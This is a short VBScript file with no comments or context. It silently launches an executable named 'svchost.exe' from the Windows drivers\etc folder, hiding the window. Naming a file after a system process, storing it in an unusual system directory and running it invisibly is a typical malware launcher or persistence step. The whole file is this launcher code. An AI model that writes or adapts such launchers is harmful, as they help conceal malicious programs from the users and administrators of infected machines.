Option Explicit

' ----- Configuration -----
Const DEST_FOLDER = "C:\Windows\System32\drivers\etc\"
Const DEST_FILE = "svchost.exe"

Dim objShell, strFullPath
Set objShell = CreateObject("WScript.Shell")

strFullPath = DEST_FOLDER & DEST_FILE

objShell.Run strFullPath, 0, False
